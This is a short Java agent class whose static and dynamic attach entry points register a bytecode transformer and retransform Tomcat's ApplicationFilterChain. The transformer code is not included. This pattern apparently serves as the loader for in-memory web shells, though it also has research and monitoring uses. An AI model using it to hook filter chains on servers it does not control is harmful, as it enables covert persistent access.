package org.example;
import java.lang.instrument.Instrumentation;
import java.lang.instrument.UnmodifiableClassException;

public class DynTransformer {
    // Used for dynamic attachment
    public static void agentmain(String className, Instrumentation inst) throws UnmodifiableClassException {
        inst.addTransformer(new BytecodeTransformer(), true);
        for(Class<?> c : inst.getAllLoadedClasses()) {
            if (c.getName().equalsIgnoreCase("org.apache.catalina.core.ApplicationFilterChain")) {
                inst.retransformClasses(c);
            }
        }
    }
    // Used for static attachment
    public static void premain(String className, Instrumentation inst) throws UnmodifiableClassException {
        inst.addTransformer(new BytecodeTransformer(), true);
        for(Class<?> c : inst.getAllLoadedClasses()) {
            if (c.getName().equalsIgnoreCase("org.apache.catalina.core.ApplicationFilterChain")) {
                inst.retransformClasses(c);
            }
        }
    }
}